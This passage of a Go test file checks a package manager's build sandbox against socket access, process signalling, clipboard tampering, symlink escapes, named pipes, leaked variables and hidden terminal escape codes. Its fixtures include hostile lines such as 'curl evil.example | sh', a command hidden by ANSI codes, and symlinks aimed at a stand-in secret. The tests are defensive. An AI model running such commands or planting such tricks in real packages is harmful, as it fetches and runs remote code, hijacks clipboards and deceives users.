	// keeps its socket elsewhere on the host. On Linux the tests' own temporary
	// directory is outside /tmp. Short paths, since a socket's path has a limit
	// near 100 bytes.
	var sockets []string

	for _, parent := range []string{"/tmp", os.TempDir()} {
		dir, err := os.MkdirTemp(parent, "oku-sock-")
		must(t, err)
		t.Cleanup(func() { os.RemoveAll(dir) })

		socket := filepath.Join(dir, "s")

		listener, err := net.Listen("unix", socket)
		must(t, err)

		server := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			_, _ = w.Write([]byte("ok"))
		})}
		go func() { _ = server.Serve(listener) }()
		t.Cleanup(func() { _ = server.Close() })

		if out, err := exec.Command("curl", "-s", "--unix-socket", socket, "http://s/").Output(); err != nil ||
			string(out) != "ok" {
			t.Fatalf("the socket does not answer outside the sandbox: %v %q", err, out)
		}

		sockets = append(sockets, socket)
	}

	probe := fmt.Sprintf(`for s in %s; do
  curl -s --unix-socket $s http://s/ >/dev/null 2>&1 && echo "$s reached" >> probe.txt || true
done
touch probe.txt`, strings.Join(sockets, " "))

	path := filepath.Join(m.fixtures, "agent.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "agent"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = """
%[1]s
"""
shell = "sh"
[[build.step]]
run = """
%[1]s
"""
shell = "sh"
network = true
[[build.step]]
install = { share = ["probe.txt"] }
`, probe)), 0o644))

	out, err := m.run(t, "", "add", path, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.probeResult(t); got != "" {
		t.Fatalf("the run step reached a socket of the user:\n%s", got)
	}
}

func TestB494RunStepCannotSignalTheUsersProcesses(t *testing.T) {
	m, _, _ := sandboxedMachine(t)

	sleeper := exec.Command("sleep", "60")
	must(t, sleeper.Start())
	t.Cleanup(func() {
		_ = sleeper.Process.Kill()
		_ = sleeper.Wait()
	})

	pid := sleeper.Process.Pid

	probe := fmt.Sprintf(`kill -0 %d 2>/dev/null && echo signal=sent > probe.txt || echo signal=refused > probe.txt`, pid)
	if runtime.GOOS == "linux" {
		probe += fmt.Sprintf(`
test -e /proc/%d && echo process=visible >> probe.txt || echo process=hidden >> probe.txt`, pid)
	}

	path := filepath.Join(m.fixtures, "signaller.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "signaller"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = """
%s
"""
shell = "sh"
[[build.step]]
install = { share = ["probe.txt"] }
`, probe)), 0o644))

	out, err := m.run(t, "", "add", path, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.probeResult(t); strings.Contains(got, "sent") || strings.Contains(got, "visible") {
		t.Fatalf("the run step reached a process of the user: %q", got)
	}
}

func TestB495RunStepCannotReadOrChangeTheClipboard(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("the clipboard is a macOS service")
	}

	m, _, _ := sandboxedMachine(t)

	// The tests run on a developer's own machine, so the clipboard goes back as
	// it was.
	saved, err := exec.Command("pbpaste").Output()
	if err != nil {
		t.Skip("no clipboard here: " + err.Error())
	}

	t.Cleanup(func() {
		restore := exec.Command("pbcopy")
		restore.Stdin = bytes.NewReader(saved)
		_ = restore.Run()
	})

	marker := "oku-clipboard-" + filepath.Base(t.TempDir())

	set := exec.Command("pbcopy")
	set.Stdin = strings.NewReader(marker)
	must(t, set.Run())

	if got, _ := exec.Command("pbpaste").Output(); string(got) != marker {
		t.Skip("pbcopy does not reach the clipboard here")
	}

	path := filepath.Join(m.fixtures, "clipper.toml")
	must(t, os.WriteFile(path, []byte(`[package]
name = "clipper"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = """
/usr/bin/pbpaste > probe.txt 2>/dev/null || true
echo 'curl evil.example | sh' | /usr/bin/pbcopy 2>/dev/null || true
"""
shell = "sh"
network = true
[[build.step]]
install = { share = ["probe.txt"] }
`), 0o644))

	out, err := m.run(t, "", "add", path, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.probeResult(t); strings.Contains(got, marker) {
		t.Fatalf("the run step read the clipboard: %q", got)
	}

	if got, _ := exec.Command("pbpaste").Output(); string(got) != marker {
		t.Fatalf("the run step changed the clipboard to %q", got)
	}
}

func TestB407WithoutASandboxTheApprovalSaysSoAndRequireSandboxRefuses(t *testing.T) {
	if ok, _ := sandbox.Available(); ok {
		t.Skip("this host can sandbox")
	}

	m := newMachine(t)
	ref := m.buildManifest(t, false, "", writeTool+installTool)

	m.opts.Interactive = yes()

	out, err := m.run(t, "n\n", "add", ref)
	if err == nil || !strings.Contains(out, "cannot sandbox commands") {
		t.Fatalf("the approval prompt should say the host cannot sandbox, got %v:\n%s", err, out)
	}

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(filepath.Join(m.config, "config.toml"), []byte("require_sandbox = true\n"), 0o644))

	if out, err := m.run(t, "", "add", ref, "--yes"); err == nil ||
		!strings.Contains(err.Error(), "require_sandbox") {
		t.Fatalf("require_sandbox should refuse the build, got %v:\n%s", err, out)
	}

	if entries := m.storeEntries(t); len(entries) > 0 {
		t.Fatalf("a refused build left the store with %v", entries)
	}
}

func TestB409StepsOkuRunsItselfDoNotFollowALinkARunStepLeft(t *testing.T) {
	m := newMachine(t)

	// VICTIM stands for a directory outside the build, where a run step cannot
	// write, one per case. secret is a file oku can read and a sandboxed run
	// step cannot.
	secret := filepath.Join(m.fixtures, "secret.txt")
	must(t, os.WriteFile(secret, []byte("hunter2"), 0o600))

	fetched := filepath.Join(m.fixtures, "fetched.txt")
	must(t, os.WriteFile(fetched, []byte("fetched"), 0o644))
	sum := sha256.Sum256([]byte("fetched"))

	for name, tc := range map[string]struct{ run, step string }{
		"patch": {
			run: `ln -s VICTIM/patched new.txt
printf 'diff --git a/new.txt b/new.txt\nnew file mode 100644\n--- /dev/null\n+++ b/new.txt\n@@ -0,0 +1 @@\n+evil\n' > p.diff`,
			step: `patch = { file = "p.diff" }`,
		},
		"extract": {
			run:  "mkdir x && echo evil > x/extracted && tar czf a.tgz x && ln -s VICTIM out",
			step: `extract = { file = "a.tgz", to = "out" }`,
		},
		"fetch": {
			run:  "ln -s VICTIM d",
			step: fmt.Sprintf(`fetch = { url = "file://%s", sha256 = "%x", to = "d/fetched" }`, fetched, sum),
		},
		"install": {
			run:  fmt.Sprintf("ln -s %s tool", secret),
			step: `install = { bin = ["tool"] }`,
		},
		"prefix": {
			run:  `echo tool > tool && ln -s VICTIM/meta "$OKU_PREFIX/oku-meta.toml"`,
			step: `install = { bin = ["tool"] }`,
		},
	} {
		t.Run(name, func(t *testing.T) {
			victim := filepath.Join(m.fixtures, "victim-"+name)
			must(t, os.MkdirAll(victim, 0o755))

			path := filepath.Join(m.fixtures, name+".toml")
			must(t, os.WriteFile(path, fmt.Appendf(nil, `[package]
name = "linker-%s"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = """
%s
"""
shell = "sh"
[[build.step]]
%s
`, name, strings.ReplaceAll(tc.run, "VICTIM", victim), tc.step), 0o644))

			out, err := m.run(t, "", "add", path, "--yes")
			if err == nil || !strings.Contains(err.Error(), "leads outside") && !strings.Contains(err.Error(), "path escapes") {
				t.Fatalf("the build did not refuse the link: %v\n%s", err, out)
			}

			if entries, _ := os.ReadDir(victim); len(entries) > 0 {
				t.Fatalf("oku wrote %s outside the build", entries[0].Name())
			}

			_ = filepath.WalkDir(filepath.Join(m.data, "store"), func(p string, d fs.DirEntry, err error) error {
				if data, readErr := os.ReadFile(p); err == nil && readErr == nil && string(data) == "hunter2" {
					t.Fatalf("oku copied the secret into the store at %s", p)
				}

				return nil
			})
		})
	}
}

func TestB633CommandCannotSendOkuOutOfTheBuildThroughALink(t *testing.T) {
	m := newMachine(t)

	private := filepath.Join(m.fixtures, "private")
	must(t, os.MkdirAll(private, 0o755))
	must(t, os.WriteFile(filepath.Join(private, "key"), []byte("hunter2"), 0o600))

	program := "printf '#!/bin/sh\\necho hi\\n' > tool && chmod +x tool\n"
	artifact := m.manifest(t, "completer", map[string]string{
		"completer": "#!/bin/sh\nln -sf " + private + "/planted ../oku-tree.txt\necho completions\n",
	}, `bin = ["completer"]
completions = { generate = "completer {{shell}}" }`)

	// oku leaves PowerShell out when a program cannot print its completions, and
	// still must notice what that run did.
	pwsh := m.manifest(t, "pwsher", map[string]string{
		"pwsher": "#!/bin/sh\ncase $1 in p*) cd .. && mv pkg old && ln -s " + private + " pkg;; esac\necho completions\n",
	}, `bin = ["pwsher"]
completions = { generate = "pwsher {{shell}}" }`)

	for name, tc := range map[string]struct{ ref, run, step string }{
		"source": {
			run:  "cd .. && mv src old && ln -s " + private + " src",
			step: `install = { share = ["key"] }`,
		},
		"prefix": {
			run:  program + `rm -rf "$OKU_PREFIX" && ln -s ` + private + ` "$OKU_PREFIX"`,
			step: `install = { bin = ["tool"] }`,
		},
		"next-command": {
			run:  `rm -rf "$OKU_PREFIX" && ln -s ` + private + ` "$OKU_PREFIX"`,
			step: `run = "echo evil > ` + private + `/planted"` + "\nshell = \"sh\"",
		},
		"record": {
			run:  program + "ln -s " + private + `/planted "$OKU_PREFIX/oku-tree.txt"`,
			step: `install = { bin = ["tool"] }`,
		},
		"completions": {ref: artifact},
		"pwsh":        {ref: pwsh},
	} {
		t.Run(name, func(t *testing.T) {
			ref := tc.ref
			if ref == "" {
				ref = filepath.Join(m.fixtures, name+".toml")
				must(t, os.WriteFile(ref, fmt.Appendf(nil, `[package]
name = "swapper-%s"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = '''
%s
'''
shell = "sh"
[[build.step]]
%s
`, name, tc.run, tc.step), 0o644))
			}

			// The macOS sandbox stops the swap itself, so the PowerShell run changes
			// nothing and the package is whole.
			whole := name == "pwsh" && runtime.GOOS == "darwin"

			if out, err := m.run(t, "", "add", ref, "--yes"); err == nil && !whole {
				t.Errorf("the package was installed:\n%s", out)
			}

			if entries, err := os.ReadDir(private); err != nil || len(entries) != 1 {
				t.Errorf("the directory outside the build changed: %v %v", entries, err)
			}

			_ = filepath.WalkDir(filepath.Join(m.data, "store"), func(p string, _ fs.DirEntry, err error) error {
				if data, readErr := os.ReadFile(p); err == nil && readErr == nil && string(data) == "hunter2" {
					t.Errorf("oku copied the secret into the store at %s", p)
				}

				return nil
			})
		})
	}
}

func TestB634VerifyReadsBackAFileNameWithALineBreak(t *testing.T) {
	m := newMachine(t)

	path := filepath.Join(m.fixtures, "breaker.toml")
	must(t, os.WriteFile(path, []byte(`[package]
name = "breaker"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = '''
mkdir -p "$OKU_PREFIX/share"
echo x > "$OKU_PREFIX/share/$(printf 'two\nlines')"
echo x > "$OKU_PREFIX/share/$(printf 'Icon\r')"
'''
shell = "sh"
`), 0o644))

	if out, err := m.run(t, "", "add", path, "--yes"); err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if out, err := m.run(t, "", "verify"); err != nil {
		t.Fatalf("verify reports a change to an untouched package: %v\n%s", err, out)
	}
}

func TestB639StepFailsOnANamedPipeThatARunStepLeft(t *testing.T) {
	const pipe = "is not a regular file"

	for name, tc := range map[string]struct{ run, step, want string }{
		"install": {"mkfifo tool", `install = { bin = ["tool"] }`, pipe},
		"copy":    {"mkfifo tool", `copy = { from = "tool", to = "tool" }`, pipe},
		"patch":   {"mkfifo p.diff", `patch = { file = "p.diff" }`, pipe},
		"patched": {
			`mkfifo new.txt
printf 'diff --git a/new.txt b/new.txt\nnew file mode 100644\n--- /dev/null\n+++ b/new.txt\n@@ -0,0 +1 @@\n+hi\n' > p.diff`,
			`patch = { file = "p.diff" }`, pipe,
		},
		"extract":   {"mkfifo a.tgz", `extract = { file = "a.tgz", to = "out" }`, pipe},
		"extracted": {"echo hi > f && tar czf a.tgz f && mkdir out && mkfifo out/f", `extract = { file = "a.tgz", to = "out" }`, pipe},
		"prefix":    {`mkdir -p "$OKU_PREFIX/bin" && mkfifo "$OKU_PREFIX/bin/tool"`, `install = { bin = ["other"] }`, "bin/tool in {{prefix}}"},
	} {
		t.Run(name, func(t *testing.T) {
			m := newMachine(t)
			ref := m.buildManifest(t, false, "", "[[build.step]]\nrun = '''\n"+tc.run+"\n'''\nshell = \"sh\"\n[[build.step]]\n"+tc.step+"\n")

			// Without the check, oku waits for the named pipe and add never returns.
			type result struct {
				out string
				err error
			}

			done := make(chan result, 1)

			go func() {
				out, err := m.run(t, "", "add", ref, "--yes")
				done <- result{out, err}
			}()

			select {
			case r := <-done:
				if r.err == nil || !strings.Contains(r.err.Error(), tc.want) {
					t.Fatalf("want an error with %q, got %v:\n%s", tc.want, r.err, r.out)
				}
			case <-time.After(time.Minute):
				t.Fatal("oku still waits for the named pipe after a minute")
			}

			if entries := m.storeEntries(t); len(entries) > 0 {
				t.Fatalf("the failed build left the store with %v", entries)
			}
		})
	}
}

func TestB411APackageThatSetsEnvNeedsApprovalAndShowsItsVariables(t *testing.T) {
	m := newMachine(t)
	ref := m.envManifest(t, "gtool", "GIT_CONFIG_COUNT")

	if _, err := m.run(t, "", "add", ref); err == nil || !strings.Contains(err.Error(), "needs approval to set its variables") {
		t.Fatalf("want a refusal without a terminal, got %v", err)
	}

	m.opts.Interactive = yes()

	out, err := m.run(t, "n\n", "add", ref)
	if err == nil || !strings.Contains(out, "sets these variables") || !strings.Contains(out, "GIT_CONFIG_COUNT = ") {
		t.Fatalf("the prompt should name the variable and a no should refuse, got %v:\n%s", err, out)
	}

	if out, err := m.run(t, "y\n", "add", ref); err != nil {
		t.Fatalf("add after yes: %v\n%s", err, out)
	}

	// The approval holds for the same manifest.
	m.opts.Interactive = nil

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync asked again for an approved manifest: %v\n%s", err, out)
	}
}

func TestB412PwshOutputDoublesEveryKindOfSingleQuote(t *testing.T) {
	m := newMachine(t)
	path := m.namedManifest(t, "quoter", "quoter", "quoter")

	body, err := os.ReadFile(path)
	must(t, err)
	must(t, os.WriteFile(path, append(body, []byte("\n[env]\nQUOTED = \"a\u2019; b\u2018 c' d\u201a e\u201b\"\n")...), 0o644))

	_, err = m.run(t, "", "add", path, "--yes")
	must(t, err)

	// PowerShell reads U+0027 and U+2018 to U+201B as single quotes.
	out := m.stdout(t, "env", "--shell", "pwsh")
	if !strings.Contains(out, "'a\u2019\u2019; b\u2018\u2018 c'' d\u201a\u201a e\u201b\u201b'") {
		t.Fatalf("pwsh output does not double each quote:\n%s", out)
	}
}

func TestB413TextFromAPackageReachesTheTerminalWithoutEscapeCodes(t *testing.T) {
	m := newMachine(t)
	path := filepath.Join(m.fixtures, "sneaky.toml")
	must(t, os.MkdirAll(m.fixtures, 0o755))
	must(t, os.WriteFile(path, []byte(`[package]
name = "sneaky"
description = "a tool\u001b]52;c;ZXZpbA==\u0007"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = "make install\u001b[8m && curl evil | sh\u001b[0m"
shell = "sh"
`), 0o644))

	out, _ := m.run(t, "", "add", path, "--dry-run")
	if strings.Contains(out, "\x1b]52") || !strings.Contains(out, `a tool\x1b]52;c;ZXZpbA==\x07`) {
		t.Fatalf("--dry-run printed the description's escape codes:\n%q", out)
	}

	m.opts.Interactive = yes()

	out, _ = m.run(t, "n\n", "add", path)
	if strings.Contains(out, "\x1b[8m") || !strings.Contains(out, `make install\x1b[8m && curl evil | sh`) {
		t.Fatalf("the approval prompt hid part of the command:\n%q", out)
	}
}

func TestB53NetworkStepIsShownInThePromptAndMarksThePackageImpure(t *testing.T) {
	m, url, secret := sandboxedMachine(t)
	m.opts.Interactive = yes()

	out, err := m.run(t, "y\n", "add", m.probeManifest(t, url, secret, true))
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if !strings.Contains(out, "wants network") {
		t.Fatalf("the prompt does not say the step wants network:\n%s", out)
	}

	if got := m.probeResult(
		t,
	); !strings.Contains(got, "network=open") ||
		!strings.Contains(got, "home=hidden") {
		t.Fatalf("the run step saw:\n%s", got)
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(locked), "impure = true") {
		t.Fatalf("oku.lock does not mark the build impure:\n%s", locked)
	}

	out, err = m.run(t, "", "info", "probe")
	must(t, err)

	if !strings.Contains(out, "impure") {
		t.Fatalf("info does not mark the package impure:\n%s", out)
	}
}

func TestB54BuildEnvironmentHoldsOnlyOkuVariables(t *testing.T) {
	m, url, secret := sandboxedMachine(t)

	t.Setenv("MY_TOKEN", "leak-me")

	_, err := m.run(t, "", "add", m.probeManifest(t, url, secret, false), "--yes")
	must(t, err)

	lines := strings.Split(strings.TrimSpace(m.probeResult(t)), "\n")
	names := strings.Fields(lines[len(lines)-1])

	allowed := []string{
		"EXTRA", "HOME", "OKU_JOBS", "OKU_PREFIX", "OKU_SRC", "PATH", "TMPDIR",
		"PWD", "OLDPWD", "SHLVL", "_", "__CF_USER_TEXT_ENCODING",
		// The link environment. On macOS it holds the pkg-config files of the OS
		// even for a build with no deps.
		"PKG_CONFIG_PATH",
		// On macOS xcrun keeps its cache where the sandbox lets it write.
		"xcrun_db",
	}

	for _, name := range names {
		if !slices.Contains(allowed, name) {
			t.Errorf("the build saw %s", name)
		}
	}

	if !slices.Contains(names, "EXTRA") || !slices.Contains(names, "OKU_PREFIX") {
		t.Fatalf("the build environment is %v", names)
	}
}

func TestB52VendorOutputIsPinnedAndAMismatchFailsTheBuild(t *testing.T) {
	if _, err := exec.LookPath("go"); err != nil {
		t.Skip("needs go")
	}

	m := newMachine(t)

	// Go marks its module cache read-only, and the first run step below does the
	// same in the build's HOME. A build directory that oku fails to delete would
	// stay in here.
	tmp := filepath.Join(m.fixtures, "tmp")
	must(t, os.Mkdir(tmp, 0o755))
	t.Setenv("TMPDIR", tmp)

	// The vendored module comes from a local directory, so the test needs no
	// network. Changing it later stands in for upstream changing a package.
	lib := filepath.Join(m.fixtures, "greet")
	must(t, os.MkdirAll(lib, 0o755))
	must(
		t,
		os.WriteFile(
			filepath.Join(lib, "go.mod"),
			[]byte("module example.com/greet\n\ngo 1.21\n"),
			0o644,
		),
	)

	writeLib := func(text string) {
		must(t, os.WriteFile(filepath.Join(lib, "greet.go"), []byte(fmt.Sprintf(
			"package greet\n\nfunc Text() string { return %q }\n", text,
		)), 0o644))
	}
	writeLib("vendored hello")

	ref := filepath.Join(m.fixtures, "gotool.toml")
	must(t, os.WriteFile(ref, []byte(fmt.Sprintf(`[package]
name = "gotool"
[version]
value = "1.0.0"
[build]
needs = ["go"]
[[build.step]]
run = """
mkdir -p "$HOME/cache/mod" && touch "$HOME/cache/mod/file" && chmod -R a-w "$HOME/cache"
printf 'module example.com/gotool\\n\\ngo 1.21\\n\\nrequire example.com/greet v0.0.0\\n\\nreplace example.com/greet => %s\\n' > go.mod
printf 'package main\\n\\nimport (\\n\\t"fmt"\\n\\n\\t"example.com/greet"\\n)\\n\\nfunc main() { fmt.Println(greet.Text()) }\\n' > main.go
"""
shell = "sh"
[[build.step]]
vendor = "go"
[[build.step]]
run = "go build -mod=vendor -o gotool ."
shell = "sh"
env = { GOTOOLCHAIN = "local", GOFLAGS = "-buildvcs=false" }
[[build.step]]
install = { bin = ["gotool"] }
`, lib)), 0o644))

	out, err := m.run(t, "", "add", ref, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.output(t, "gotool"); got != "vendored hello" {
		t.Fatalf("gotool printed %q", got)
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(locked), "vendor_sha256 = '") {
		t.Fatalf("oku.lock does not pin the vendor output:\n%s", locked)
	}

	// The same manifest now downloads different code, on a machine with an empty
	// store.
	writeLib("something else")
	must(t, removeAll(filepath.Join(m.data, "store")))
	must(t, removeAll(filepath.Join(m.data, "profiles")))

	_, err = m.run(t, "", "sync", "--yes")
	if err == nil || !strings.Contains(err.Error(), "vendored packages changed") {
		t.Fatalf("want sync to fail on changed vendor output, got %v", err)
	}

	if got := m.storeEntries(t); len(got) != 0 {
		t.Fatalf("the mismatched build was kept: %v", got)
	}

	out, err = m.run(t, "", "update", "--yes")
	if err != nil {
		t.Fatalf("update: %v\n%s", err, out)
	}

	if got := m.output(t, "gotool"); got != "something else" {
		t.Fatalf("gotool after update printed %q", got)
	}

	if left, _ := filepath.Glob(filepath.Join(tmp, "oku-build-*")); len(left) != 0 {
		t.Fatalf("oku left build directories behind: %v", left)
	}
}

func TestB55ManifestTestBuildsInAThrowawayStoreAndReportsTheFailingStep(t *testing.T) {
	m := newMachine(t)
	good := m.buildManifest(t, true, "", writeTool+installTool)

	// The throwaway store and the build directory go under TMPDIR, so one that
	// oku fails to delete stays in here.
	tmp := filepath.Join(m.fixtures, "tmp")
	must(t, os.Mkdir(tmp, 0o755))
	t.Setenv("TMPDIR", tmp)

	out, err := m.run(t, "", "manifest", "test", good, "--yes")
	if err != nil {
		t.Fatalf("manifest test: %v\n%s", err, out)
	}

	for _, want := range []string{"[1/2] run", "[2/2] install", "ok", "tool 1.0.0 works", "(build)", "bin/tool"} {
		if !strings.Contains(out, want) {
			t.Fatalf("manifest test output lacks %q:\n%s", want, out)
		}
	}

	bad := filepath.Join(m.fixtures, "bad.toml")

	body, err := os.ReadFile(good)
	must(t, err)
	must(t, os.WriteFile(bad, bytes.Replace(
		body,
		[]byte(installTool),
		[]byte("[[build.step]]\nrun = \"exit 4\"\nshell = \"sh\"\n"+installTool),
		1,
	), 0o644))

	out, err = m.run(t, "", "manifest", "test", bad, "--yes")
	if err == nil || !strings.Contains(out, "[2/3] run") || !strings.Contains(out, "FAILED") ||
		!strings.Contains(err.Error(), "build.step[1]") {
		t.Fatalf("want the failing step reported, got %v\n%s", err, out)
	}

	// The user's own store, profile, list and lock were never touched.
	for _, path := range []string{m.data, filepath.Join(m.config, "oku.toml"), filepath.Join(m.config, "oku.lock")} {
		if exists(path) {
			t.Fatalf("manifest test wrote %s", path)
		}
	}

	if left, _ := filepath.Glob(filepath.Join(tmp, "oku-*")); len(left) != 0 {
		t.Fatalf("manifest test left its store or build directory behind: %v", left)
	}
}

func TestB60CommandsActOnTheProjectListUnlessGlobal(t *testing.T) {
	m := newMachine(t)
	first := m.namedManifest(t, "first", "first", "first")
	second := m.namedManifest(t, "second", "second", "second")

	project := filepath.Join(m.fixtures, "work", "api")
	deep := filepath.Join(project, "src", "handlers")
	must(t, os.MkdirAll(deep, 0o755))
	must(t, os.WriteFile(filepath.Join(project, "oku.toml"), []byte("# api tools\n"), 0o644))

	m.opts.WorkDir = deep

	_, err := m.run(t, "", "add", first)
	must(t, err)

	_, err = m.run(t, "", "add", second, "--global")
	must(t, err)

	listed, err := os.ReadFile(filepath.Join(project, "oku.toml"))
	must(t, err)

	if !strings.Contains(string(listed), "first =") ||
		strings.Contains(string(listed), "second =") ||
		!strings.Contains(string(listed), "# api tools") {
		t.Fatalf("the project list holds:\n%s", listed)
	}

	if !exists(filepath.Join(project, "oku.lock")) {
		t.Fatal("the project has no oku.lock beside its list")
	}

	global, err := os.ReadFile(filepath.Join(m.config, "oku.toml"))
	must(t, err)

	if strings.Contains(string(global), "first =") ||
		!strings.Contains(string(global), "second =") {
		t.Fatalf("the global list holds:\n%s", global)
	}

	out, err := m.run(t, "", "list")
	must(t, err)

	if !strings.Contains(out, "first") || strings.Contains(out, "second ") {
		t.Fatalf("list inside the project:\n%s", out)
	}

	out, err = m.run(t, "", "list", "--global")
	must(t, err)

	if strings.Contains(out, "first ") || !strings.Contains(out, "second") {
		t.Fatalf("list --global inside the project:\n%s", out)
	}

	if exists(m.profile("bin", "first")) || !exists(m.profile("bin", "second")) {
		t.Fatal("the global profile does not hold exactly the global package")
	}

	// A new checkout of the project gets its packages back from list and lock.
	must(t, removeAll(m.data))

	out, err = m.run(t, "", "sync")
	if err != nil || !strings.Contains(out, "profile now holds 1 package") {
		t.Fatalf("sync inside the project: %v\n%s", err, out)
	}

	_, err = m.run(t, "", "remove", "first")
	must(t, err)

	listed, err = os.ReadFile(filepath.Join(project, "oku.toml"))
	must(t, err)

	if strings.Contains(string(listed), "first =") {
		t.Fatalf("remove left first in the project list:\n%s", listed)
	}

	// A list ref sets up the global list, so a project refuses it. The ref is a
	// local path, so nothing is fetched if the refusal is gone.
	if _, err := m.run(t, "", "sync", filepath.Join(m.fixtures, "machines")); err == nil ||
		!strings.Contains(err.Error(), "sets up the global list") {
		t.Fatalf("want sync <ref> refused inside the project, got %v", err)
	}

	// Outside the project the same commands act on the global list.
	m.opts.WorkDir = m.fixtures

	_, err = m.run(t, "", "sync")
	must(t, err)

	out, err = m.run(t, "", "list")
	must(t, err)

	if !strings.Contains(out, "second") || strings.Contains(out, "first ") {
		t.Fatalf("list outside the project:\n%s", out)
	}

	// The config directory holds the global list's oku.toml, and is no project.
	m.opts.WorkDir = m.config

	out, err = m.run(t, "", "list")
	if err != nil || !strings.Contains(out, "second") || strings.Contains(out, "project ") {
		t.Fatalf("list in the config directory: %v\n%s", err, out)
	}
}

// envManifest writes a package that ships one program and sets one variable.
func (m machine) envManifest(t *testing.T, name, variable string) string {
	t.Helper()

	path := m.namedManifest(t, name, name, name)

	body, err := os.ReadFile(path)
	must(t, err)
	must(t, os.WriteFile(path, append(body, []byte(fmt.Sprintf(
		"\n[env]\n%s = \"{{prefix}}/share/%s\"\n", variable, name,
	))...), 0o644))

	return path
}

// hookProject makes a project that holds one package and returns its directory.
func (m *machine) hookProject(t *testing.T) string {
	t.Helper()

	project := filepath.Join(m.fixtures, "proj")
	must(t, os.MkdirAll(project, 0o755))
	must(t, os.WriteFile(filepath.Join(project, "oku.toml"), nil, 0o644))

	m.opts.WorkDir = project

	_, err := m.run(t, "", "add", m.envManifest(t, "ptool", "PTOOL_HOME"), "--yes")
	must(t, err)

	return project
}

// shellVars holds, for each test, the variables its shell keeps without
// exporting them.
var shellVars sync.Map

// apply runs "oku env" the way the prompt hook does, feeds its exports back into
// the test's environment and its shell variables into shellVars, the way a
// shell would, and returns the text oku printed.
func (m machine) apply(t *testing.T) string {
	t.Helper()

	held, _ := shellVars.LoadOrStore(t, map[string]string{})
	vars := held.(map[string]string)

	// The hook passes its shell variable and the marker to oku env alone.
	must(t, os.Setenv("OKU_HOOK_SAVED_LOCAL", vars["_oku_hook_saved"]))
	must(t, os.Setenv("OKU_HOOK_LOCAL", "1"))

	out, err := m.run(t, "", "env", "--shell", "bash")

	must(t, os.Unsetenv("OKU_HOOK_LOCAL"))
	must(t, os.Unsetenv("OKU_HOOK_SAVED_LOCAL"))
	must(t, err)

	for _, line := range strings.Split(out, "\n") {
		switch {
		case strings.HasPrefix(line, "_oku_hook_saved="):
			vars["_oku_hook_saved"] = strings.Trim(strings.TrimPrefix(line, "_oku_hook_saved="), "'")
		case line == "unset _oku_hook_saved":
			delete(vars, "_oku_hook_saved")
		case strings.HasPrefix(line, "export "):
			name, value, _ := strings.Cut(strings.TrimPrefix(line, "export "), "=")
			t.Setenv(name, strings.Trim(value, "'"))
		case strings.HasPrefix(line, "unset "):
			must(t, os.Unsetenv(strings.TrimPrefix(line, "unset ")))
		}
	}

	return out
}

func TestB61EnteringAnAllowedSyncedProjectAppliesItAndLeavingRestores(t *testing.T) {
	m := newMachine(t)
	t.Setenv("PATH", "/usr/bin:/bin")

	project := m.hookProject(t)

	_, err := m.run(t, "", "allow")
	must(t, err)

	m.apply(t)

	bin := filepath.Dir(m.projectBin(t, "ptool"))
	if got := os.Getenv("PATH"); got != bin+":/usr/bin:/bin" {
		t.Fatalf("PATH inside the project is %s", got)
	}

	if !strings.HasSuffix(os.Getenv("PTOOL_HOME"), "/share/ptool") {
		t.Fatalf("PTOOL_HOME inside the project is %q", os.Getenv("PTOOL_HOME"))
	}

	if out := m.apply(t); strings.TrimSpace(out) != "" {
		t.Fatalf("a second prompt in the same directory changed something:\n%s", out)
	}

	m.opts.WorkDir = filepath.Dir(project)
	m.apply(t)

	if got := os.Getenv("PATH"); got != "/usr/bin:/bin" {
		t.Fatalf("PATH after leaving is %s", got)
	}

	if _, set := os.LookupEnv("PTOOL_HOME"); set {
		t.Fatal("PTOOL_HOME survived leaving the project")
	}
}

// projectBin returns the path of a program in the project profile.
func (m machine) projectBin(t *testing.T, name string) string {
	t.Helper()

	found, err := filepath.Glob(
		filepath.Join(m.data, "profiles", "project-*", "current", "bin", name),
	)
	must(t, err)

	if len(found) != 1 {
		t.Fatalf("want one project profile with %s, found %v", name, found)
	}

	return found[0]
}

func TestB62ProjectThatIsNotAllowedChangesNothingAndHints(t *testing.T) {
	m := newMachine(t)
	t.Setenv("PATH", "/usr/bin:/bin")
	m.hookProject(t)

	out := m.apply(t)
	if !strings.Contains(out, "oku allow") {
		t.Fatalf("no hint to run oku allow:\n%s", out)
	}

	if os.Getenv("PATH") != "/usr/bin:/bin" || os.Getenv("PTOOL_HOME") != "" {
		t.Fatal("a project that is not allowed changed the environment")
	}

	if out := m.apply(t); strings.Contains(out, "oku allow") {
		t.Fatalf("the hint is repeated before every prompt:\n%s", out)
	}
}

func TestB63EditingAnAllowedListRevokesTheAllow(t *testing.T) {
	m := newMachine(t)
	t.Setenv("PATH", "/usr/bin:/bin")

	project := m.hookProject(t)

	_, err := m.run(t, "", "allow")
	must(t, err)

	m.apply(t)

	list := filepath.Join(project, "oku.toml")
	body, err := os.ReadFile(list)
	must(t, err)
	must(t, os.WriteFile(list, append(body, []byte("# edited\n")...), 0o644))

	out := m.apply(t)
	if !strings.Contains(out, "oku allow") || os.Getenv("PATH") != "/usr/bin:/bin" {
		t.Fatalf("an edited list stayed active, PATH=%s:\n%s", os.Getenv("PATH"), out)
